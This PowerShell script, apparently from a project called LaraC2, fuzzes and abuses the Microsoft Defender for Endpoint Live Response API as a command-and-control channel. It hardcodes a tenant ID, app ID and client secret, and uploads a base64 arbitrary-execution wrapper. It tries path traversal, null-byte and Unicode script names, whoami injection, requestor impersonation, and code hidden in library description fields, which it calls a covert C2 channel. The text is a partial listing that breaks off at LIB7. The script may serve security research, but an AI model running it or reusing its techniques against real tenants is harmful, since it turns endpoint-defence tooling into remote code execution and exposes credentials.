# ============================================================================
#   ITERATION 10 - MEGA CONSOLIDATED STRESS TEST
#   LaraC2 Framework Research - MDE Live Response Attack Surface
#
#   Consolidates ALL untested vectors from iter1-9 + new creative approaches
#
#   PHASE 1: API Input Validation (Scriptless Execution - 12 tests)
#   PHASE 2: Forbidden Character Matrix (10 tests with hex proof)
#   PHASE 3: Wrapper + Execution Variants (5 tests)
#   PHASE 4: Internal MDE/SenseIR Probing
#   PHASE 5: Transcript Side Channel Expansion
#   PHASE 6: Library Enumeration + Novel Vectors
#   PHASE 7: Multi-Machine Context Verification
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$PrimaryTarget = "0eb5275e814daed7bd60d139a48e9fed6bc61d56",  # ws4 (Win11)
    [string]$SecondaryTarget = "b0b5282ec14e5f05707d6c3154050610777bcbde"  # ws2 (Win10)
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

$scriptDir = Join-Path $PSScriptRoot "scripts"
$global:AllResults = [ordered]@{}
$global:PhaseResults = [ordered]@{}

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITER10 - MEGA CONSOLIDATED STRESS TEST" -ForegroundColor Cyan
Write-Host "  Primary: ws4 ($PrimaryTarget) | Secondary: ws2 ($SecondaryTarget)" -ForegroundColor Cyan
Write-Host "  Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
Write-Host "[AUTH] Token acquired (expires: $($tokenResponse.expires_on))" -ForegroundColor Green

# Common separator for string building (avoids pipe-in-string parse issues)
$SEP = ' | '

# ========================================================================
#  HELPER FUNCTIONS (consolidated from all iterations)
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token)
    $curlArgs = @('-sS','-w','%{http_code}','-X','POST','-H',"Authorization: Bearer $Token",
        '-F','HasParameters=true','-F','OverrideIfExists=true',
        '-F',"file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles')
    $curlOut = & curl.exe @curlArgs 2>&1
    $curlStr = $curlOut -join "`n"
    $httpCode = ""; if ($curlStr -match '(\d{3})$') { $httpCode = $Matches[1] }
    if ($curlStr -match '"sha256"') { return @{ OK=$true; Code=$httpCode; Raw=$curlStr } }
    return @{ OK=$false; Code=$httpCode; Error=$curlStr }
}

function Execute-LR {
    param([string]$MachineId, [hashtable]$CommandObj, [string]$Token, [int]$MaxWaitSec=240)
    $body = $CommandObj | ConvertTo-Json -Depth 5
    $actionId = $null
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $body
        $actionId = $resp.id
    } catch {
        $errMsg = "$_"
        if ($errMsg -match "ActiveRequestAlreadyExists") {
            if ($errMsg -match '"id"\s*:\s*"([\w-]+)"') {
                try {
                    $cancelBody = @{ Comment="iter10_clear" } | ConvertTo-Json -Compress
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($Matches[1])/cancel" -Headers $jsonH -Method POST -Body $cancelBody | Out-Null
                    Start-Sleep -Seconds 20
                    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $body
                    $actionId = $resp.id
                } catch { return @{ Status="BLOCKED"; Output="$_"; ActionId=$null } }
            }
        } else { return @{ Status="API_ERROR"; Output=$errMsg; ActionId=$null } }
    }
    if (-not $actionId) { return @{ Status="NO_ID"; Output="No action ID"; ActionId=$null } }

    $iterations = [math]::Ceiling($MaxWaitSec / 3)
    for ($i = 1; $i -le $iterations; $i++) {
        Start-Sleep -Seconds 3
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $authH
            if ($status.status -eq "Succeeded") {
                $output = ""
                for ($idx = 0; $idx -lt $CommandObj.Commands.Count; $idx++) {
                    try {
                        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $authH
                        if ($dlResp.value) {
                            $content = Invoke-WebRequest -Uri $dlResp.value -UseBasicParsing
                            $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                            try {
                                $json = $text | ConvertFrom-Json
                                if ($json.script_output) { $output += $json.script_output }
                                elseif ($json.script_errors) { $output += "SCRIPT_ERRORS: $($json.script_errors)" }
                                $output += "`nEXIT_CODE: $($json.exit_code)"
                            } catch { $output += $text }
                        }
                    } catch { $output += "DL_ERROR_IDX${idx}: $_" }
                }
                return @{ Status="SUCCESS"; Output=$output; ActionId=$actionId }
            }
            elseif ($status.status -in @("Failed","Cancelled")) {
                return @{ Status=$status.status; Output="Action $($status.status)"; ActionId=$actionId }
            }
        } catch {}
        if (($i % 10) -eq 0) { Write-Host "    Polling... $($i*3)s" -ForegroundColor Gray }
    }
    return @{ Status="TIMEOUT"; Output="Exceeded ${MaxWaitSec}s"; ActionId=$actionId }
}

# API-only test (no execution on endpoint, just tests API validation)
function Test-APIValidation {
    param([hashtable]$CommandObj, [string]$Label, [string]$MachineId=$PrimaryTarget)
    $body = $CommandObj | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $body
        # API accepted it — cancel immediately to not consume the slot
        if ($resp.id) {
            try {
                $cancelBody = @{ Comment="validation_test" } | ConvertTo-Json -Compress
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($resp.id)/cancel" -Headers $jsonH -Method POST -Body $cancelBody | Out-Null
            } catch {}
        }
        return @{ Status="ACCEPTED"; Output="API accepted (id=$($resp.id))"; HttpCode="200"; ActionId=$resp.id }
    } catch {
        $errMsg = "$_"
        $httpCode = "?"; if ($errMsg -match "(\d{3})") { $httpCode = $Matches[1] }
        $truncErr = if ($errMsg.Length -gt 400) { $errMsg.Substring(0,400) } else { $errMsg }
        if ($errMsg -match "ActiveRequestAlreadyExists") {
            return @{ Status="ACTIVE_EXISTS"; Output="Slot busy"; HttpCode=$httpCode }
        }
        return @{ Status="REJECTED"; Output=$truncErr; HttpCode=$httpCode }
    }
}

function Execute-B64 {
    param([string]$MachineId, [string]$PayloadScript, [string]$Token, [int]$MaxWaitSec=300)
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($PayloadScript))
    return Execute-LR -MachineId $MachineId -CommandObj @{
        Commands = @(@{
            type = "RunScript"
            params = @(
                @{ key="ScriptName"; value="st3_b64exec.ps1" },
                @{ key="Args"; value=$b64 }
            )
        })
        Comment = "iter10_b64"
    } -Token $Token -MaxWaitSec $MaxWaitSec
}

function Log-Result {
    param([string]$TestId, [string]$Status, [string]$Detail="")
    $color = if ($Status -in @("SUCCESS","ACCEPTED","PASS")) { "Green" }
             elseif ($Status -in @("REJECTED","BLOCKED","FAIL")) { "Red" }
             else { "Yellow" }
    Write-Host "  [$TestId] $Status" -ForegroundColor $color
    if ($Detail -and $Detail.Length -gt 0) {
        $lines = $Detail -split "`n" | Select-Object -First 5
        foreach ($l in $lines) { if ($l.Trim()) { Write-Host "    $($l.Trim())" -ForegroundColor Gray } }
    }
    $global:AllResults[$TestId] = @{ Status=$Status; Output=$Detail }
}

# ========================================================================
#  PHASE 0: UPLOAD REQUIRED SCRIPTS
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Yellow
Write-Host "  PHASE 0: UPLOAD COMPONENT SCRIPTS" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

$scriptsToUpload = @(
    "st3_b64exec.ps1", "st3_bare.ps1", "st3_argsforbidden.ps1",
    "st3_cmdwrap.ps1", "st3_deep.ps1", "st3_internal.ps1", "st3_transcript.ps1"
)
$uploadedOK = @()
foreach ($sn in $scriptsToUpload) {
    $path = Join-Path $scriptDir $sn
    if (-not (Test-Path $path)) { Write-Host "  SKIP: $sn (not found)" -ForegroundColor Gray; continue }
    $tmpFile = Join-Path $env:TEMP $sn
    Copy-Item $path $tmpFile -Force
    $r = Upload-ScriptCurl -FileName $sn -FilePath $tmpFile -Token $token
    Remove-Item $tmpFile -Force -ErrorAction SilentlyContinue
    if ($r.OK) { Write-Host "  OK: $sn" -ForegroundColor Green; $uploadedOK += $sn }
    else { Write-Host "  FAIL: $sn (HTTP $($r.Code))" -ForegroundColor Red }
    Start-Sleep -Seconds 10
}
Write-Host "  Uploaded: $($uploadedOK.Count)/$($scriptsToUpload.Count)" -ForegroundColor Cyan
Start-Sleep -Seconds 5

# ========================================================================
#  PHASE 1: API INPUT VALIDATION — SCRIPTLESS EXECUTION (12 tests)
#  Goal: Can we execute code WITHOUT uploading a script to the library?
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 1: SCRIPTLESS EXECUTION (API Input Validation)" -ForegroundColor Magenta
Write-Host "  Goal: Direct command execution without library upload" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

# A1: Empty ScriptName
Write-Host "[A1] Empty ScriptName" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="" }) }); Comment="A1_empty" }
Log-Result "A1_EMPTY_SCRIPTNAME" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A2: Inline PowerShell in ScriptName field
Write-Host "[A2] Inline PS code as ScriptName" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="Write-Output 'INJECTED'" }) }); Comment="A2_inline" }
Log-Result "A2_INLINE_CODE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A3: Path traversal — relative
Write-Host "[A3] Path traversal (relative)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="..\..\Windows\System32\WindowsPowerShell\v1.0\profile.ps1" }) }); Comment="A3_pathrel" }
Log-Result "A3_PATH_TRAVERSAL_REL" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A4: Path traversal — absolute
Write-Host "[A4] Path traversal (absolute)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="C:\Windows\System32\calc.exe" }) }); Comment="A4_pathabs" }
Log-Result "A4_PATH_TRAVERSAL_ABS" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A5: System script that exists on disk
Write-Host "[A5] Reference system script (winrm.cmd)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="winrm.cmd" }) }); Comment="A5_sysscript" }
Log-Result "A5_SYSTEM_SCRIPT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A6: Nonexistent random script name
Write-Host "[A6] Nonexistent script name" -ForegroundColor Yellow
$rndName = "nonexist_$(Get-Random).ps1"
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value=$rndName }) }); Comment="A6_noexist" }
Log-Result "A6_NONEXISTENT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A7: ScriptName with null byte injection
Write-Host "[A7] Null byte in ScriptName" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1`0.txt" }) }); Comment="A7_null" }
Log-Result "A7_NULL_BYTE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A8: URL-encoded ScriptName
Write-Host "[A8] URL-encoded ScriptName" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="%73%74%33%5f%62%61%72%65%2e%70%73%31" }) }); Comment="A8_urlencode" }
Log-Result "A8_URL_ENCODED" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A9: Unicode variation of ScriptName
Write-Host "[A9] Unicode fullwidth ScriptName" -ForegroundColor Yellow
$unicodeName = [char]0xFF53 + [char]0xFF54 + [char]0xFF13 + [char]0xFF3F + [char]0xFF42 + [char]0xFF41 + [char]0xFF52 + [char]0xFF45 + [char]0xFF0E + [char]0xFF50 + [char]0xFF53 + [char]0xFF11
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value=$unicodeName }) }); Comment="A9_unicode" }
Log-Result "A9_UNICODE_FULLWIDTH" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A10: Unknown command type
Write-Host "[A10] Unknown command type 'Execute'" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="Execute"; params=@(@{ key="Command"; value="whoami" }) }); Comment="A10_exectype" }
Log-Result "A10_UNKNOWN_CMD_TYPE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A11: RunScript without ScriptName param (only Args)
Write-Host "[A11] RunScript with only Args (no ScriptName)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="Args"; value="whoami /priv" }) }); Comment="A11_argsonly" }
Log-Result "A11_ARGS_ONLY" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A12: Comment field injection (test if Comment is processed)
Write-Host "[A12] Comment field with PS code" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="$(whoami)" }
Log-Result "A12_COMMENT_INJECTION" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A13: PutFile + RunScript chain (use API's PutFile to drop then execute)
Write-Host "[A13] PutFile + RunScript chain (no library upload)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{
    Commands = @(
        @{ type="PutFile"; params=@(@{ key="FileName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }
    )
    Comment = "A13_chain"
}
Log-Result "A13_PUTFILE_CHAIN" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A14: GetFile command type test
Write-Host "[A14] GetFile command type" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="GetFile"; params=@(@{ key="Path"; value="C:\Windows\System32\drivers\etc\hosts" }) }); Comment="A14_getfile" }
Log-Result "A14_GETFILE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# --- EXPANDED API FUZZING: Undocumented fields, unknown types, creative vectors ---

# A15: externalID field (undocumented - response shows it, can we SET it?)
Write-Host "[A15] externalID field injection" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A15_extid"; externalID="ITER10_CUSTOM_CORR_ID" }
Log-Result "A15_EXTERNAL_ID" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A16: title field (undocumented - does API accept custom title?)
Write-Host "[A16] title field injection" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A16_title"; title="Custom LR Action Title" }
Log-Result "A16_TITLE_FIELD" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A17: scope field (used for Isolate/Scan - does LR accept it?)
Write-Host "[A17] scope field on LiveResponse" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A17_scope"; scope="Full" }
Log-Result "A17_SCOPE_FIELD" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A18: Remediate command type (interactive-only — does API accept?)
Write-Host "[A18] Remediate command type" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="Remediate"; params=@(@{ key="Path"; value="C:\Windows\Temp\test.txt" }) }); Comment="A18_remediate" }
Log-Result "A18_REMEDIATE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A19: Analyze command type (interactive-only)
Write-Host "[A19] Analyze command type" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="Analyze"; params=@(@{ key="Path"; value="C:\Windows\System32\cmd.exe" }) }); Comment="A19_analyze" }
Log-Result "A19_ANALYZE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A20: Unknown param key "ScriptContent" (inline code without library?)
Write-Host "[A20] ScriptContent param key" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptContent"; value="Write-Output 'INLINE_EXEC'" }) }); Comment="A20_content" }
Log-Result "A20_SCRIPT_CONTENT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A21: Unknown param key "Timeout" (can we set custom timeout?)
Write-Host "[A21] Timeout param key" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }, @{ key="Timeout"; value="600" }) }); Comment="A21_timeout" }
Log-Result "A21_TIMEOUT_KEY" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A22: Unknown param key "WorkingDirectory"
Write-Host "[A22] WorkingDirectory param key" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }, @{ key="WorkingDirectory"; value="C:\Windows\System32" }) }); Comment="A22_workdir" }
Log-Result "A22_WORKING_DIR" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A23: Reversed command ordering (GetFile BEFORE RunScript — should fail per docs)
Write-Host "[A23] Reversed command order (GetFile then RunScript)" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="GetFile"; params=@(@{ key="Path"; value="C:\\Windows\\System32\\drivers\\etc\\hosts" } ) }, @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A23_reversed" }
Log-Result "A23_REVERSED_ORDER" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A24: Triple-chain PutFile+RunScript+GetFile (all 3 types together)
Write-Host "[A24] Triple chain: PutFile+RunScript+GetFile" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="PutFile"; params=@(@{ key="FileName"; value="st3_bare.ps1" }) }, @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }, @{ type="GetFile"; params=@(@{ key="Path"; value="C:\\Windows\\System32\\drivers\\etc\\hosts" }) }); Comment="A24_triple" }
Log-Result "A24_TRIPLE_CHAIN" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A25: No Comment field (docs say optional, iter7 says required — verify)
Write-Host "[A25] No Comment field" -ForegroundColor Yellow
$noCommentBody = @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }) }
$r = Test-APIValidation -CommandObj $noCommentBody
Log-Result "A25_NO_COMMENT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A26: Empty Commands array
Write-Host "[A26] Empty Commands array" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(); Comment="A26_empty_cmds" }
Log-Result "A26_EMPTY_COMMANDS" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A27: Duplicate ScriptName key (two ScriptName params)
Write-Host "[A27] Duplicate ScriptName params" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }, @{ key="ScriptName"; value="st3_b64exec.ps1" }) }); Comment="A27_dupname" }
Log-Result "A27_DUP_SCRIPTNAME" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A28: ScriptName with directory separator (subfolder reference)
Write-Host "[A28] ScriptName with subdirectory" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="scripts\st3_bare.ps1" }) }); Comment="A28_subdir" }
Log-Result "A28_SUBDIR_SCRIPT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A29: requestSource field (set custom source name)
Write-Host "[A29] requestSource field injection" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A29_reqsrc"; requestSource="CustomApp" }
Log-Result "A29_REQUEST_SOURCE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A30: Massive Args payload (test size limits)
Write-Host "[A30] Massive Args payload (10KB)" -ForegroundColor Yellow
$bigArgs = "A" * 10240
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }, @{ key="Args"; value=$bigArgs }) }); Comment="A30_bigargs" }
Log-Result "A30_MASSIVE_ARGS" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A31: Multiple commands — 5x RunScript in one API call
Write-Host "[A31] 5x RunScript in one API call" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{
    Commands = @(
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }
    )
    Comment = "A31_5x"
}
Log-Result "A31_5X_RUNSCRIPT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A32: PutFile with RunScript name (can PutFile deploy and RunScript execute same name?)
Write-Host "[A32] PutFile drops file then RunScript references different name" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{
    Commands = @(
        @{ type="PutFile"; params=@(@{ key="FileName"; value="st3_cmdwrap.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_b64exec.ps1" }, @{ key="Args"; value="whoami" }) }
    )
    Comment = "A32_put_run_diff"
}
Log-Result "A32_PUTFILE_DIFF_RUN" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# A33: requestor field injection (impersonate different user)
Write-Host "[A33] requestor field injection" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }); Comment="A33_impersonate"; requestor="admin@contoso.com" }
Log-Result "A33_REQUESTOR_INJECT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

$global:PhaseResults["Phase1_Scriptless"] = ($global:AllResults.Keys | Where-Object { $_ -match "^A\d" }).Count

# ========================================================================
#  PHASE 1.5: LIBRARY API PARAMETER FUZZING
#  Goal: Test all library upload params, file types, description injection
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 1.5: LIBRARY API PARAMETER FUZZING" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

# LIB1: Upload .bat file (does library accept non-.ps1?)
Write-Host "[LIB1] Upload .bat file to library" -ForegroundColor Yellow
$batContent = "@echo off`r`necho BATCH_EXEC_TEST`r`nwhoami"
$batPath = Join-Path $env:TEMP "test_iter10.bat"
$batContent | Set-Content $batPath -Encoding ASCII
$r = Upload-ScriptCurl -FileName "test_iter10.bat" -FilePath $batPath -Token $token
Log-Result "LIB1_BAT_UPLOAD" $(if($r.OK){"ACCEPTED"}else{"REJECTED"}) "HTTP=$($r.Code)"
Remove-Item $batPath -Force -ErrorAction SilentlyContinue
Start-Sleep 8

# LIB2: Upload .cmd file
Write-Host "[LIB2] Upload .cmd file to library" -ForegroundColor Yellow
$cmdContent = "@echo off`r`necho CMD_EXEC_TEST"
$cmdPath = Join-Path $env:TEMP "test_iter10.cmd"
$cmdContent | Set-Content $cmdPath -Encoding ASCII
$r = Upload-ScriptCurl -FileName "test_iter10.cmd" -FilePath $cmdPath -Token $token
Log-Result "LIB2_CMD_UPLOAD" $(if($r.OK){"ACCEPTED"}else{"REJECTED"}) "HTTP=$($r.Code)"
Remove-Item $cmdPath -Force -ErrorAction SilentlyContinue
Start-Sleep 8

# LIB3: Upload .py file
Write-Host "[LIB3] Upload .py file to library" -ForegroundColor Yellow
$pyContent = "import os`nprint('PYTHON_EXEC_TEST')`nprint(os.popen('whoami').read())"
$pyPath = Join-Path $env:TEMP "test_iter10.py"
$pyContent | Set-Content $pyPath -Encoding UTF8
$r = Upload-ScriptCurl -FileName "test_iter10.py" -FilePath $pyPath -Token $token
Log-Result "LIB3_PY_UPLOAD" $(if($r.OK){"ACCEPTED"}else{"REJECTED"}) "HTTP=$($r.Code)"
Remove-Item $pyPath -Force -ErrorAction SilentlyContinue
Start-Sleep 8

# LIB4: Upload .exe file (binary)
Write-Host "[LIB4] Upload .exe file (4-byte stub)" -ForegroundColor Yellow
$exeStub = [byte[]]@(0x4D, 0x5A, 0x90, 0x00)  # MZ header only
$exePath = Join-Path $env:TEMP "test_iter10.exe"
[System.IO.File]::WriteAllBytes($exePath, $exeStub)
$r = Upload-ScriptCurl -FileName "test_iter10.exe" -FilePath $exePath -Token $token
Log-Result "LIB4_EXE_UPLOAD" $(if($r.OK){"ACCEPTED"}else{"REJECTED"}) "HTTP=$($r.Code)"
Remove-Item $exePath -Force -ErrorAction SilentlyContinue
Start-Sleep 8

# LIB5: Upload with Description containing PS code (covert C2 channel)
Write-Host "[LIB5] Description field with PS code" -ForegroundColor Yellow
$descPayload = 'Write-Output "INJECTED_VIA_DESC"; whoami'
$libDescBody = "--boundary`r`nContent-Disposition: form-data; name=`"file`"; filename=`"st3_desc_test.ps1`"`r`nContent-Type: application/octet-stream`r`n`r`nWrite-Output 'DESC_TEST'`r`n--boundary`r`nContent-Disposition: form-data; name=`"Description`"`r`n`r`n$descPayload`r`n--boundary`r`nContent-Disposition: form-data; name=`"HasParameters`"`r`n`r`ntrue`r`n--boundary`r`nContent-Disposition: form-data; name=`"OverrideIfExists`"`r`n`r`ntrue`r`n--boundary--"
try {
    $descResult = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers @{ "Authorization"="Bearer $token" } -Method POST -ContentType "multipart/form-data; boundary=boundary" -Body ([System.Text.Encoding]::UTF8.GetBytes($libDescBody))
    Log-Result "LIB5_DESC_INJECTION" "UPLOADED" "desc=$descPayload"
} catch { Log-Result "LIB5_DESC_INJECTION" "REJECTED" "$_" }
Start-Sleep 8

# LIB6: Upload with ParametersDescription field
Write-Host "[LIB6] ParametersDescription field" -ForegroundColor Yellow
$paramDescBody = "--boundary2`r`nContent-Disposition: form-data; name=`"file`"; filename=`"st3_paramdesc.ps1`"`r`nContent-Type: application/octet-stream`r`n`r`nparam(`$x) Write-Output `$x`r`n--boundary2`r`nContent-Disposition: form-data; name=`"HasParameters`"`r`n`r`ntrue`r`n--boundary2`r`nContent-Disposition: form-data; name=`"OverrideIfExists`"`r`n`r`ntrue`r`n--boundary2`r`nContent-Disposition: form-data; name=`"ParametersDescription`"`r`n`r`nAccepts code to execute`r`n--boundary2--"
try {
    $pdResult = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers @{ "Authorization"="Bearer $token" } -Method POST -ContentType "multipart/form-data; boundary=boundary2" -Body ([System.Text.Encoding]::UTF8.GetBytes($paramDescBody))
    Log-Result "LIB6_PARAMS_DESC" "UPLOADED" "ParametersDescription accepted"
} catch { Log-Result "LIB6_PARAMS_DESC" "REJECTED" "$_" }
Start-Sleep 8

# LIB7: Try running the .bat file via RunScript (does API restrict to .ps1?)
